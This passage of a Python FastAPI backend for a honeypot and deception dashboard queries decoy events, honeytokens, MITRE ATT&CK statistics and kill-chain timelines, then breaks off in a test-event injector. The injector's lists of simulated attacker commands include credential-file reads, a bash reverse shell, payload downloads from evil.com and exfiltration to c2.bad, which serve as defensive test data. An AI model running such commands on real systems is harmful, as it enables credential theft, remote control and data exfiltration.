    if not db_pool:
        return JSONResponse({"events": [], "error": "DB not connected"}, status_code=503)

    _start = time.time()
    if severity:
        async with db_pool.acquire() as conn:
            total_row = await conn.fetchrow(
                "SELECT COUNT(*) AS total FROM decoy_events WHERE severity = $1",
                severity,
            )
            total = total_row["total"] if total_row else 0
            rows = await conn.fetch(
                """
                SELECT event_id, timestamp, decoy_name, event_type,
                       source_ip::TEXT, severity, raw_data, mitre_techniques
                FROM decoy_events
                WHERE severity = $1
                ORDER BY timestamp DESC LIMIT $2 OFFSET $3
            """,
                severity,
                limit,
                offset,
            )
    else:
        async with db_pool.acquire() as conn:
            total_row = await conn.fetchrow("SELECT COUNT(*) AS total FROM decoy_events")
            total = total_row["total"] if total_row else 0
            rows = await conn.fetch(
                """
                SELECT event_id, timestamp, decoy_name, event_type,
                       source_ip::TEXT, severity, raw_data, mitre_techniques
                FROM decoy_events
                ORDER BY timestamp DESC LIMIT $1 OFFSET $2
            """,
                limit,
                offset,
            )
    DB_QUERY_LATENCY.labels(query="events").observe(time.time() - _start)

    return {
        "events": [
            {
                "event_id": r["event_id"],
                "timestamp": r["timestamp"].isoformat(),
                "decoy_name": r["decoy_name"],
                "event_type": r["event_type"],
                "source_ip": r["source_ip"],
                "severity": r["severity"],
                "raw_data": _parse_raw(r["raw_data"]),
                "mitre_techniques": _json_field(r["mitre_techniques"]),
            }
            for r in rows
        ],
        "offset": offset,
        "limit": limit,
        "total": total,
    }


# ── REST: Honeytokens ───────────────────────────────
@app.get("/api/honeytokens", dependencies=[Depends(require_api_key)])
async def get_honeytokens(limit: int = 50, offset: int = 0):
    """Honeytoken trigger events with per-token aggregation."""
    limit = max(1, min(limit, 1000))
    offset = max(0, offset)
    if not db_pool:
        return JSONResponse({"honeytokens": [], "error": "DB not connected"}, status_code=503)

    _start = time.time()
    async with db_pool.acquire() as conn:
        total_row = await conn.fetchrow("""
            SELECT COUNT(DISTINCT raw_data->>'token_name') AS total
            FROM decoy_events
            WHERE event_type LIKE 'honeytoken.%'
        """)
        total = total_row["total"] if total_row else 0

        rows = await conn.fetch(
            """
            SELECT
                raw_data->>'token_name' AS token_name,
                raw_data->>'token_type' AS token_type,
                raw_data->>'accessed_path' AS path,
                raw_data->>'access_vector' AS last_access_vector,
                decoy_name,
                COUNT(*) AS trigger_count,
                MAX(timestamp) AS last_triggered,
                MIN(timestamp) AS first_triggered,
                COUNT(DISTINCT source_ip) AS unique_ips,
                COUNT(DISTINCT session_id) AS unique_sessions,
                array_agg(DISTINCT source_ip::text ORDER BY source_ip::text) AS source_ips
            FROM decoy_events
            WHERE event_type LIKE 'honeytoken.%'
            GROUP BY token_name, token_type, path, last_access_vector, decoy_name
            ORDER BY last_triggered DESC
            LIMIT $1 OFFSET $2
        """,
            limit,
            offset,
        )
    DB_QUERY_LATENCY.labels(query="honeytokens").observe(time.time() - _start)

    return {
        "honeytokens": [
            {
                "token_name": r["token_name"],
                "token_type": r["token_type"],
                "path": r["path"],
                "decoy_name": r["decoy_name"],
                "trigger_count": r["trigger_count"],
                "unique_ips": r["unique_ips"],
                "unique_sessions": r["unique_sessions"],
                "last_triggered": r["last_triggered"].isoformat() if r["last_triggered"] else None,
                "first_triggered": r["first_triggered"].isoformat() if r["first_triggered"] else None,
                "last_access_vector": r["last_access_vector"],
                "source_ips": r["source_ips"] or [],
            }
            for r in rows
        ],
        "offset": offset,
        "limit": limit,
        "total": total,
    }


@app.get("/api/honeytokens/{token_name}/events", dependencies=[Depends(require_api_key)])
async def get_honeytoken_events(token_name: str, limit: int = 50, offset: int = 0):
    """Trigger history for a specific honeytoken."""
    limit = max(1, min(limit, 500))
    offset = max(0, offset)
    if not db_pool:
        return JSONResponse({"events": [], "error": "DB not connected"}, status_code=503)

    _start = time.time()
    async with db_pool.acquire() as conn:
        rows = await conn.fetch(
            """
            SELECT
                event_id, timestamp, decoy_name, session_id,
                event_type, source_ip, severity, raw_data
            FROM decoy_events
            WHERE event_type LIKE 'honeytoken.%'
              AND raw_data->>'token_name' = $1
            ORDER BY timestamp DESC
            LIMIT $2 OFFSET $3
        """,
            token_name,
            limit,
            offset,
        )
    DB_QUERY_LATENCY.labels(query="honeytoken_events").observe(time.time() - _start)

    return {
        "events": [
            {
                "event_id": str(r["event_id"]),
                "timestamp": r["timestamp"].isoformat(),
                "decoy_name": r["decoy_name"],
                "session_id": r["session_id"],
                "event_type": r["event_type"],
                "source_ip": str(r["source_ip"]) if r["source_ip"] else None,
                "severity": r["severity"],
                "data": _parse_raw(r["raw_data"]),
            }
            for r in rows
        ],
        "offset": offset,
        "limit": limit,
    }


# ── REST: MITRE technique heatmap ───────────────────
@app.get("/api/mitre", dependencies=[Depends(require_api_key)])
async def get_mitre_summary(limit: int = 30, offset: int = 0):
    limit = max(1, min(limit, 1000))
    offset = max(0, offset)
    if not db_pool:
        return JSONResponse({"techniques": [], "error": "DB not connected"}, status_code=503)

    async with db_pool.acquire() as conn:
        total_row = await conn.fetchrow("""
            SELECT COUNT(*) AS total FROM (
                SELECT t.tech->>'technique_id', t.tech->>'technique_name', t.tech->>'tactic'
                FROM decoy_events e,
                     jsonb_array_elements(e.mitre_techniques) AS t(tech)
                WHERE e.timestamp > NOW() - INTERVAL '7 days'
                GROUP BY t.tech->>'technique_id', t.tech->>'technique_name', t.tech->>'tactic'
            ) sub
        """)
        total_count = total_row["total"] if total_row else 0

        rows = await conn.fetch(
            """
            SELECT
                t.tech->>'technique_id' AS technique_id,
                t.tech->>'technique_name' AS technique_name,
                t.tech->>'tactic' AS tactic,
                COUNT(*) AS total,
                COUNT(DISTINCT e.source_ip) AS actors,
                MAX(e.timestamp) AS last_seen
            FROM decoy_events e,
                 jsonb_array_elements(e.mitre_techniques) AS t(tech)
            WHERE e.timestamp > NOW() - INTERVAL '7 days'
            GROUP BY t.tech->>'technique_id',
                     t.tech->>'technique_name',
                     t.tech->>'tactic'
            ORDER BY total DESC
            LIMIT $1 OFFSET $2
        """,
            limit,
            offset,
        )

    return {
        "techniques": [
            {
                "technique_id": r["technique_id"],
                "technique_name": r["technique_name"],
                "tactic": r["tactic"],
                "total": r["total"],
                "actors": r["actors"],
                "last_seen": r["last_seen"].isoformat() if r["last_seen"] else None,
            }
            for r in rows
        ],
        "total": total_count,
        "offset": offset,
        "limit": limit,
    }


# ── REST: Engage Effectiveness ──────────────────────
TACTIC_TO_ENGAGE = {
    "discovery": "EAC0004 — Pocket Litter",
    "credential-access": "EAC0005 — Lure",
    "lateral-movement": "EAC0014 — Network Manipulation",
    "execution": "EAC0006 — Behavioral Analytics",
    "persistence": "EAC0021 — Monitoring",
    "exfiltration": "EAC0003 — Burn Notice",
    "collection": "EAC0004 — Pocket Litter",
    "command-and-control": "EAC0014 — Network Manipulation",
    "privilege-escalation": "EAC0006 — Behavioral Analytics",
    "impact": "EAC0003 — Burn Notice",
    "defense-evasion": "EAC0006 — Behavioral Analytics",
    "initial-access": "EAC0005 — Lure",
    "reconnaissance": "EAC0004 — Pocket Litter",
}


@app.get("/api/engage", dependencies=[Depends(require_api_key)])
async def get_engage(limit: int = 100, offset: int = 0):
    limit = max(1, min(limit, 1000))
    offset = max(0, offset)
    if not db_pool:
        return JSONResponse({"engage": [], "error": "DB not connected"}, status_code=503)

    async with db_pool.acquire() as conn:
        rows = await conn.fetch(
            """
            WITH session_tactics AS (
                -- aggregate distinct tactics per session (pre-computed once)
                SELECT e.session_id,
                       COUNT(DISTINCT t.tech->>'tactic') AS tactic_count,
                       MIN(e.timestamp) AS session_start,
                       MAX(e.timestamp) AS session_end
                FROM decoy_events e,
                     jsonb_array_elements(e.mitre_techniques) AS t(tech)
                WHERE e.timestamp > NOW() - INTERVAL '7 days'
                GROUP BY e.session_id
            ),
            kill_chain_sessions AS (
                -- sessions with >= 3 distinct tactics
                SELECT session_id
                FROM session_tactics
                WHERE tactic_count >= 3
            )
            SELECT
                t.tech->>'technique_id' AS tid,
                t.tech->>'technique_name' AS tname,
                t.tech->>'tactic' AS tactic,
                COUNT(*) AS times_observed,
                COUNT(DISTINCT e.session_id) AS sessions,
                COUNT(DISTINCT e.session_id) FILTER (
                    WHERE e.session_id IN (SELECT session_id FROM kill_chain_sessions)
                ) AS kill_chains,
                AVG(EXTRACT(EPOCH FROM e.timestamp - st.session_start)) AS avg_dur,
                MAX(e.timestamp) AS last_seen
            FROM decoy_events e
            JOIN jsonb_array_elements(e.mitre_techniques) AS t(tech) ON TRUE
            LEFT JOIN session_tactics st ON st.session_id = e.session_id
            WHERE e.timestamp > NOW() - INTERVAL '7 days'
            GROUP BY t.tech->>'technique_id', t.tech->>'technique_name', t.tech->>'tactic'
            ORDER BY times_observed DESC LIMIT $1 OFFSET $2
        """,
            limit,
            offset,
        )

    engage = []
    for r in rows:
        tactic = r["tactic"] or "unknown"
        activity = TACTIC_TO_ENGAGE.get(tactic, "EAC0021 — Monitoring")
        dur = float(r["avg_dur"]) if r["avg_dur"] else 0
        eff = min(1.0, (dur / 300) * 0.5 + (r["kill_chains"] / max(r["sessions"], 1)) * 0.5)
        engage.append(
            {
                "technique_id": r["tid"],
                "technique_name": r["tname"],
                "engage_activity": activity,
                "times_observed": r["times_observed"],
                "effectiveness": round(eff, 2),
                "last_seen": r["last_seen"].isoformat() if r["last_seen"] else None,
            }
        )
    return {"engage": engage, "offset": offset, "limit": limit}


# ── REST: Top IPs ──────────────────────────────────
@app.get("/api/top-ips", dependencies=[Depends(require_api_key)])
async def get_top_ips(hours: int = 24, limit: int = 15):
    hours = max(1, min(hours, 8760))  # cap at 1 year
    limit = max(1, min(limit, 1000))
    if not db_pool:
        return JSONResponse({"ips": [], "error": "DB not connected"}, status_code=503)
    _start = time.time()
    async with db_pool.acquire() as conn:
        rows = await conn.fetch(
            f"""
            SELECT source_ip::TEXT, COUNT(*) AS events,
                   MAX(severity) AS max_severity, COUNT(DISTINCT session_id) AS sessions
            FROM decoy_events
            WHERE timestamp > NOW() - make_interval(hours => $1) AND {_routable_ip_filter()}
            GROUP BY source_ip ORDER BY events DESC LIMIT $2
        """,
            hours,
            limit,
        )
    DB_QUERY_LATENCY.labels(query="top_ips").observe(time.time() - _start)
    return {"ips": [dict(r) for r in rows]}


# ── REST: Kill Chain Timeline — per-session detail ─
TACTIC_COLORS = {
    "reconnaissance": "#4CAF50",
    "resource-development": "#66BB6A",
    "initial-access": "#8BC34A",
    "execution": "#FF9800",
    "persistence": "#F44336",
    "privilege-escalation": "#E91E63",
    "defense-evasion": "#9C27B0",
    "credential-access": "#673AB7",
    "discovery": "#2196F3",
    "lateral-movement": "#00BCD4",
    "collection": "#009688",
    "exfiltration": "#795548",
    "command-and-control": "#607D8B",
    "impact": "#F44336",
}

TACTIC_DISPLAY_NAMES = {
    "reconnaissance": "Reconnaissance",
    "resource-development": "Resource Development",
    "initial-access": "Initial Access",
    "execution": "Execution",
    "persistence": "Persistence",
    "privilege-escalation": "Privilege Escalation",
    "defense-evasion": "Defense Evasion",
    "credential-access": "Credential Access",
    "discovery": "Discovery",
    "lateral-movement": "Lateral Movement",
    "collection": "Collection",
    "exfiltration": "Exfiltration",
    "command-and-control": "Command and Control",
    "impact": "Impact",
}

TACTIC_IDS = {
    "reconnaissance": "TA0043",
    "resource-development": "TA0042",
    "initial-access": "TA0001",
    "execution": "TA0002",
    "persistence": "TA0003",
    "privilege-escalation": "TA0004",
    "defense-evasion": "TA0005",
    "credential-access": "TA0006",
    "discovery": "TA0007",
    "lateral-movement": "TA0008",
    "collection": "TA0009",
    "command-and-control": "TA0011",
    "exfiltration": "TA0010",
    "impact": "TA0040",
}


@app.get("/api/sessions/{session_id}/kill-chain", dependencies=[Depends(require_api_key)])
async def get_session_kill_chain(session_id: str):
    """Kill chain timeline for a single session — phases in chronological order."""
    _validate_session_id(session_id)
    if not db_pool:
        return JSONResponse({"error": "DB not connected"}, status_code=503)

    _start = time.time()
    async with db_pool.acquire() as conn:
        # Check the session exists
        exists = await conn.fetchval(
            "SELECT EXISTS(SELECT 1 FROM decoy_events WHERE session_id = $1)",
            session_id,
        )
        if not exists:
            raise HTTPException(status_code=404, detail="Session not found")

        rows = await conn.fetch(
            """
            SELECT
                t.tech->>'tactic' AS tactic,
                MIN(e.timestamp) AS first_seen,
                MAX(e.timestamp) AS last_seen,
                jsonb_agg(DISTINCT t.tech->>'technique_id') AS techniques,
                COUNT(*) AS event_count
            FROM decoy_events e,
                 jsonb_array_elements(e.mitre_techniques) AS t(tech)
            WHERE e.session_id = $1
              AND jsonb_array_length(e.mitre_techniques) > 0
              AND e.timestamp > NOW() - INTERVAL '30 days'
            GROUP BY t.tech->>'tactic'
            ORDER BY first_seen ASC
            LIMIT 50
            """,
            session_id,
        )

        # Get session time span for duration calculation
        span = await conn.fetchrow(
            """
            SELECT MIN(timestamp) AS start_time, MAX(timestamp) AS end_time
            FROM decoy_events WHERE session_id = $1
            """,
            session_id,
        )
    DB_QUERY_LATENCY.labels(query="session_kill_chain").observe(time.time() - _start)

    phases = []
    for r in rows:
        tactic_key = r["tactic"] or "unknown"
        technique_ids = _json_field(r["techniques"])
        phases.append(
            {
                "tactic": TACTIC_DISPLAY_NAMES.get(tactic_key, tactic_key.replace("-", " ").title()),
                "tactic_id": TACTIC_IDS.get(tactic_key, ""),
                "first_seen": r["first_seen"].isoformat() if r["first_seen"] else None,
                "last_seen": r["last_seen"].isoformat() if r["last_seen"] else None,
                "techniques": [t for t in technique_ids if isinstance(t, str)],
                "event_count": r["event_count"],
                "color": TACTIC_COLORS.get(tactic_key, "#9E9E9E"),
            }
        )

    duration_seconds = None
    if span and span["start_time"] and span["end_time"]:
        duration_seconds = int((span["end_time"] - span["start_time"]).total_seconds())

    return {
        "session_id": session_id,
        "phases": phases,
        "total_tactics": len(phases),
        "kill_chain_detected": len(phases) >= 3,
        "duration_seconds": duration_seconds,
    }


# ── REST: Kill Chain Timelines ─────────────────────
PHASE_ORDER = [
    "reconnaissance",
    "resource-development",
    "initial-access",
    "execution",
    "persistence",
    "privilege-escalation",
    "defense-evasion",
    "credential-access",
    "discovery",
    "lateral-movement",
    "collection",
    "command-and-control",
    "exfiltration",
    "impact",
]


@app.get("/api/kill-chains", dependencies=[Depends(require_api_key)])
async def get_kill_chains(limit: int = 20, offset: int = 0):
    limit = max(1, min(limit, 1000))
    offset = max(0, offset)
    if not db_pool:
        return JSONResponse({"sessions": [], "error": "DB not connected"}, status_code=503)

    _start = time.time()
    async with db_pool.acquire() as conn:
        rows = await conn.fetch(
            f"""
            SELECT e.session_id, MAX(e.source_ip)::TEXT AS source_ip,
                MAX(e.decoy_name) AS decoy_name, MAX(e.raw_data->>'username') AS auth_username,
                EXTRACT(EPOCH FROM MAX(e.timestamp) - MIN(e.timestamp))::INT AS duration_seconds,
                COUNT(*) FILTER (WHERE e.event_type IN ('command.exec','command')) AS command_count,
                MIN(e.timestamp) AS start_time,
                COALESCE(jsonb_agg(DISTINCT t.tech) FILTER (WHERE t.tech IS NOT NULL), '[]'::jsonb) AS mitre_techniques,
                COALESCE(array_agg(DISTINCT (t.tech->>'tactic')) FILTER (WHERE t.tech->>'tactic' IS NOT NULL), ARRAY[]::TEXT[]) AS attack_phases
            FROM decoy_events e
            LEFT JOIN LATERAL jsonb_array_elements(e.mitre_techniques) AS t(tech) ON TRUE
            WHERE {_routable_ip_filter("e.source_ip")}
            GROUP BY e.session_id HAVING COUNT(DISTINCT (t.tech->>'tactic')) >= 3
            ORDER BY MIN(e.timestamp) DESC LIMIT $1 OFFSET $2
        """,
            limit,
            offset,
        )
    DB_QUERY_LATENCY.labels(query="kill_chains").observe(time.time() - _start)

    results = []
    for r in rows:
        techniques = _json_field(r["mitre_techniques"])
        phases_raw = [p for p in (r["attack_phases"] or []) if p]
        phase_details = []
        for phase in PHASE_ORDER:
            if phase in phases_raw:
                techs_in_phase = [t for t in techniques if isinstance(t, dict) and t.get("tactic") == phase]
                phase_details.append(
                    {
                        "phase": phase,
                        "index": PHASE_ORDER.index(phase),
                        "techniques": [
                            {"id": t.get("technique_id", ""), "name": t.get("technique_name", "")}
                            for t in techs_in_phase
                        ],
                    }
                )
        results.append(
            {
                "session_id": r["session_id"],
                "source_ip": r["source_ip"],
                "auth_username": r["auth_username"],
                "decoy_name": r["decoy_name"],
                "duration_seconds": r["duration_seconds"],
                "command_count": r["command_count"],
                "start_time": r["start_time"].isoformat() if r["start_time"] else None,
                "phase_count": len(phase_details),
                "phases": phase_details,
            }
        )
    # Build top-10 summary for quick analyst access
    top_sessions = []
    for r in results[:10]:
        top_sessions.append(
            {
                "session_id": r["session_id"],
                "source_ip": r["source_ip"],
                "tactic_count": r["phase_count"],
                "duration_seconds": r["duration_seconds"],
            }
        )

    return {"sessions": results, "top_sessions": top_sessions}


# ── REST: Duration Histogram ───────────────────────
DURATION_BUCKETS = [
    ("0-10s", 0, 10),
    ("10-30s", 10, 30),
    ("30s-1m", 30, 60),
    ("1-5m", 60, 300),
    ("5-15m", 300, 900),
    ("15-60m", 900, 3600),
    ("60m+", 3600, None),
]


@app.get("/api/duration-histogram", dependencies=[Depends(require_api_key)])
async def get_duration_histogram():
    if not db_pool:
        return JSONResponse({"buckets": [], "error": "DB not connected"}, status_code=503)
    async with db_pool.acquire() as conn:
        rows = await conn.fetch(f"""
            SELECT EXTRACT(EPOCH FROM MAX(timestamp) - MIN(timestamp))::INT AS duration_seconds
            FROM decoy_events WHERE {_routable_ip_filter()}
            GROUP BY session_id HAVING EXTRACT(EPOCH FROM MAX(timestamp) - MIN(timestamp)) > 0
            ORDER BY duration_seconds
            LIMIT 50000
        """)
    durations = [r["duration_seconds"] for r in rows]
    buckets = []
    for label, lo, hi in DURATION_BUCKETS:
        count = sum(1 for d in durations if (lo <= d < hi if hi else d >= lo))
        buckets.append({"label": label, "count": count, "lo": lo, "hi": hi})
    total = len(durations)
    avg = sum(durations) / total if total > 0 else 0
    median = sorted(durations)[total // 2] if total > 0 else 0
    return {
        "buckets": buckets,
        "total_sessions": total,
        "avg_seconds": round(avg, 1),
        "median_seconds": round(median, 1),
    }


# ── REST: Geographic Breakdown ─────────────────────
@app.get("/api/geo", dependencies=[Depends(require_api_key)])
async def get_geo_breakdown(hours: int = 168):
    hours = max(1, min(hours, 8760))  # cap at 1 year
    if not db_pool:
        return JSONResponse({"countries": [], "error": "DB not connected"}, status_code=503)
    async with db_pool.acquire() as conn:
        rows = await conn.fetch(
            f"""
            SELECT e.geo->>'country' AS country_code, e.geo->>'country_name' AS country_name,
                COUNT(DISTINCT e.session_id) AS sessions, COUNT(DISTINCT e.source_ip::TEXT) AS unique_ips,
                SUM(CASE WHEN e.event_type IN ('command.exec','command') THEN 1 ELSE 0 END) AS total_commands,
                AVG(EXTRACT(EPOCH FROM sub.dur)) AS avg_duration
            FROM decoy_events e
            LEFT JOIN LATERAL (SELECT MAX(e2.timestamp) - MIN(e2.timestamp) AS dur FROM decoy_events e2 WHERE e2.session_id = e.session_id) sub ON TRUE
            WHERE e.geo IS NOT NULL AND e.geo->>'country' IS NOT NULL
              AND {_routable_ip_filter("e.source_ip")} AND e.timestamp > NOW() - make_interval(hours => $1)
            GROUP BY e.geo->>'country', e.geo->>'country_name' ORDER BY sessions DESC
            LIMIT 500
        """,
            hours,
        )
    return {
        "countries": [
            {
                "country_code": r["country_code"],
                "country_name": r["country_name"] or r["country_code"],
                "sessions": r["sessions"],
                "unique_ips": r["unique_ips"],
                "total_commands": r["total_commands"] or 0,
                "avg_duration": round(float(r["avg_duration"]), 1) if r["avg_duration"] else 0,
            }
            for r in rows
        ],
        "period_hours": hours,
    }


# ── REST: Sensor Health ───────────────────────────
@app.get("/api/health/sensors", dependencies=[Depends(require_api_key)])
async def sensor_health():
    """Full operational health status for all platform components."""
    now = datetime.now(UTC)
    result: dict = {
        "timestamp": now.isoformat(),
        "components": {},
        "decoys": [],
        "alerts": {},
    }

    # ── NATS health ──
    try:
        nats_connected = nc is not None and nc.is_connected
        nats_info: dict = {"status": "healthy" if nats_connected else "unhealthy", "connected": nats_connected}
        if nats_connected:
            t0 = time.monotonic()
            await nc.flush(timeout=2)
            nats_info["latency_ms"] = round((time.monotonic() - t0) * 1000, 1)
        result["components"]["nats"] = nats_info
    except Exception as e:
        logger.warning("NATS health check failed: %s", e)
        result["components"]["nats"] = {"status": "unhealthy", "connected": False}

    # ── Database health ──
    try:
        if db_pool:
            pool_size = db_pool.get_size()
            pool_free = db_pool.get_idle_size()
            # Expose utilization percentage, not raw pool sizes (avoid leaking capacity details)
            utilization = round(((pool_size - pool_free) / pool_size) * 100, 1) if pool_size > 0 else 0
            result["components"]["database"] = {
                "status": "healthy" if pool_free > 0 else "degraded",
                "connected": True,
                "pool_utilization_pct": utilization,
            }
        else:
            result["components"]["database"] = {"status": "unhealthy", "connected": False}
    except Exception as e:
        logger.warning("Database health check failed: %s", e)
        result["components"]["database"] = {"status": "unhealthy", "connected": False}

    # ── Pipeline health ──
    try:
        if db_pool:
            async with db_pool.acquire() as conn:
                row = await conn.fetchrow("""
                    SELECT
                        COUNT(*) AS total,
                        COUNT(*) FILTER (WHERE severity IN ('critical','high')) AS errors
                    FROM decoy_events
                    WHERE timestamp > NOW() - INTERVAL '1 hour'
                """)
            total = row["total"] if row else 0
            errors = row["errors"] if row else 0
            error_rate = round((errors / total) * 100, 2) if total > 0 else 0.0
            pipeline_status = "healthy"
            if error_rate > 10:
                pipeline_status = "degraded"
            if total == 0:
                pipeline_status = "idle"
            result["components"]["pipeline"] = {
                "status": pipeline_status,
                "events_last_hour": total,
                "errors_last_hour": errors,
                "error_rate": error_rate,
            }
        else:
            result["components"]["pipeline"] = {"status": "unknown"}
    except Exception as e:
        logger.warning("Pipeline health check failed: %s", e)
        result["components"]["pipeline"] = {"status": "unhealthy"}

    # ── Decoy health ──
    try:
        if db_pool:
            async with db_pool.acquire() as conn:
                decoy_rows = await conn.fetch("""
                    SELECT
                        decoy_name,
                        MAX(raw_data->>'decoy_type') AS decoy_type,
                        MAX(timestamp) AS last_event,
                        COUNT(*) AS events_hour,
                        COUNT(DISTINCT session_id) FILTER (
                            WHERE event_type = 'connection.new'
                              AND session_id NOT IN (
                                SELECT session_id FROM decoy_events WHERE event_type = 'session.end'
                              )
                        ) AS sessions_active
                    FROM decoy_events
                    WHERE timestamp > NOW() - INTERVAL '1 hour'
                    GROUP BY decoy_name
                    ORDER BY decoy_name
                """)
            fifteen_min_ago = now - timedelta(minutes=15)
            for r in decoy_rows:
                last_event = r["last_event"]
                if last_event and last_event.tzinfo is None:
                    last_event = last_event.replace(tzinfo=UTC)
                if last_event and last_event >= fifteen_min_ago:
                    decoy_status = "active"
                elif last_event:
                    decoy_status = "stale"
                else:
                    decoy_status = "offline"
                result["decoys"].append(
                    {
                        "name": r["decoy_name"],
                        "type": r["decoy_type"] or "unknown",
                        "status": decoy_status,
                        "last_event": last_event.isoformat() if last_event else None,
                        "events_last_hour": r["events_hour"],
                        "sessions_active": r["sessions_active"],
                    }
                )
    except Exception as e:
        logger.warning("Decoy health check failed: %s", e)
        result["decoys"] = []

    # ── Alerts ──
    try:
        if db_pool:
            async with db_pool.acquire() as conn:
                alert_rows = await conn.fetch("""
                    SELECT severity, COUNT(*) AS cnt
                    FROM decoy_events
                    WHERE severity IN ('critical', 'high', 'medium')
                      AND timestamp > NOW() - INTERVAL '1 hour'
                    GROUP BY severity
                """)
            by_severity = {r["severity"]: r["cnt"] for r in alert_rows}
            result["alerts"] = {
                "total_last_hour": sum(by_severity.values()),
                "by_severity": by_severity,
            }
        else:
            result["alerts"] = {}
    except Exception as e:
        logger.warning("Alert health check failed: %s", e)
        result["alerts"] = {}

    return result


@app.get("/api/health/overview", dependencies=[Depends(require_api_key)])
async def health_overview():
    """Simplified component health for the dashboard header bar."""
    components: dict = {}

    # ── NATS ──
    try:
        nats_ok = nc is not None and nc.is_connected
        components["nats"] = "green" if nats_ok else "red"
    except Exception:
        components["nats"] = "red"

    # ── Database ──
    try:
        if db_pool:
            pool_free = db_pool.get_idle_size()
            pool_size = db_pool.get_size()
            if pool_free == 0 and pool_size > 0:
                components["database"] = "yellow"
            else:
                components["database"] = "green"
        else:
            components["database"] = "red"
    except Exception:
        components["database"] = "red"

    # ── Pipeline ──
    try:
        if db_pool:
            async with db_pool.acquire() as conn:
                row = await conn.fetchrow("""
                    SELECT
                        COUNT(*) AS total,
                        COUNT(*) FILTER (WHERE severity IN ('critical','high')) AS errors
                    FROM decoy_events
                    WHERE timestamp > NOW() - INTERVAL '1 hour'
                """)
            total = row["total"] if row else 0
            errors = row["errors"] if row else 0
            error_rate = (errors / total * 100) if total > 0 else 0
            if total == 0:
                components["pipeline"] = "yellow"
            elif error_rate > 10:
                components["pipeline"] = "yellow"
            else:
                components["pipeline"] = "green"
        else:
            components["pipeline"] = "red"
    except Exception:
        components["pipeline"] = "red"

    # ── Decoys ──
    try:
        if db_pool:
            async with db_pool.acquire() as conn:
                row = await conn.fetchrow("""
                    SELECT COUNT(DISTINCT decoy_name) AS active
                    FROM decoy_events
                    WHERE timestamp > NOW() - INTERVAL '15 minutes'
                """)
            active = row["active"] if row else 0
            if active == 0:
                components["decoys"] = "red"
            else:
                components["decoys"] = "green"
        else:
            components["decoys"] = "red"
    except Exception:
        components["decoys"] = "red"

    # Overall: red if any component is red, yellow if any yellow, else green
    statuses = list(components.values())
    if "red" in statuses:
        overall = "red"
    elif "yellow" in statuses:
        overall = "yellow"
    else:
        overall = "green"

    return {
        "overall": overall,
        "components": components,
    }


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
#  DEV: Test event injection
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

RECON_COMMANDS = ["whoami", "id", "uname -a", "hostname", "w", "last"]
DISCOVERY_COMMANDS = [
    "cat /etc/passwd",
    "ls -la /root",
    "ps aux",
    "netstat -tlnp",
    "ifconfig",
    "cat /proc/version",
    "find / -name '*.pem' 2>/dev/null",
    "df -h",
    "env",
]
CREDENTIAL_COMMANDS = ["cat /etc/shadow", "cat ~/.ssh/id_rsa", "cat ~/.ssh/authorized_keys", "cat ~/.aws/credentials"]
LATERAL_COMMANDS = ["ssh root@10.0.0.5", "ssh admin@192.168.1.10", "scp /tmp/data.tgz user@10.0.0.8:/tmp/"]
PERSIST_COMMANDS = [
    "crontab -e",
    "echo '* * * * * /tmp/s' >> /var/spool/cron/root",
    "echo 'ssh-rsa AAAA...' >> ~/.ssh/authorized_keys",
]
C2_COMMANDS = ["wget http://evil.com/payload.sh", "curl http://c2.bad/s -o /tmp/s", "chmod +x /tmp/s"]
EXEC_COMMANDS = ["/tmp/s -p 4444", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "python3 -c 'import socket; ...'"]
COLLECTION_COMMANDS = ["tar czf /tmp/data.tgz /etc", "tar czf /tmp/keys.tgz ~/.ssh", "zip -r /tmp/www.zip /var/www"]
EXFIL_COMMANDS = ["scp /tmp/data.tgz attacker@c2.bad:/loot/", "curl -X POST http://c2.bad/exfil -d @/tmp/data.tgz"]
EVASION_COMMANDS = ["unset HISTFILE", "history -c", "rm -f ~/.bash_history", "iptables -F"]
ATTACK_PHASES = [
    RECON_COMMANDS,
    DISCOVERY_COMMANDS,
    CREDENTIAL_COMMANDS,
    C2_COMMANDS,
    EXEC_COMMANDS,
    LATERAL_COMMANDS,
    PERSIST_COMMANDS,
    COLLECTION_COMMANDS,
    EXFIL_COMMANDS,
    EVASION_COMMANDS,
]

SAMPLE_GEOS = [
    {"country": "CN", "country_name": "China", "city": "Beijing", "latitude": 39.9, "longitude": 116.4},
    {"country": "RU", "country_name": "Russia", "city": "Moscow", "latitude": 55.7, "longitude": 37.6},
    {"country": "US", "country_name": "United States", "city": "New York", "latitude": 40.7, "longitude": -74.0},
    {"country": "DE", "country_name": "Germany", "city": "Berlin", "latitude": 52.5, "longitude": 13.4},
    {"country": "BR", "country_name": "Brazil", "city": "Sao Paulo", "latitude": -23.5, "longitude": -46.6},
    {"country": "KR", "country_name": "South Korea", "city": "Seoul", "latitude": 37.6, "longitude": 127.0},
    {"country": "IR", "country_name": "Iran", "city": "Tehran", "latitude": 35.7, "longitude": 51.4},
    {"country": "VN", "country_name": "Vietnam", "city": "Hanoi", "latitude": 21.0, "longitude": 105.8},
    {"country": "IN", "country_name": "India", "city": "Mumbai", "latitude": 19.1, "longitude": 72.9},
    {"country": "NL", "country_name": "Netherlands", "city": "Amsterdam", "latitude": 52.4, "longitude": 4.9},
]


def _make_raw_event(event_type, session_id, src_ip, username, decoy_name, ts, command="", geo=None):
    event_id = str(uuid.uuid4())[:12]
    data = {"client_ip": src_ip, "username": username}
    if command:
        data["command"] = command
        data["response"] = "..."
    return {
        "event_id": event_id,
        "timestamp": ts.isoformat(),
        "decoy_name": decoy_name,
        "decoy_tier": 2,
        "session_id": session_id,
        "event_type": event_type,
        "source_ip": src_ip,
        "source_port": random.randint(40000, 65000),
        "data": data,
        "raw_data": data,
        "geo": geo or random.choice(SAMPLE_GEOS),
    }


if os.getenv("DASHBOARD_ENABLE_TEST_ENDPOINTS", "").lower() in ("1", "true", "yes"):

    @app.post("/api/test/inject", dependencies=[Depends(require_api_key)])
    async def inject_test_event():
        all_commands = (
            RECON_COMMANDS
            + DISCOVERY_COMMANDS
            + CREDENTIAL_COMMANDS
            + LATERAL_COMMANDS
            + C2_COMMANDS
            + EXEC_COMMANDS
            + COLLECTION_COMMANDS
            + EVASION_COMMANDS
        )
        cmd = random.choice(all_commands)
        src_ip = f"{random.choice([198, 203, 45, 91, 185])}.{random.randint(1, 254)}.{random.randint(1, 254)}.{random.randint(1, 254)}"
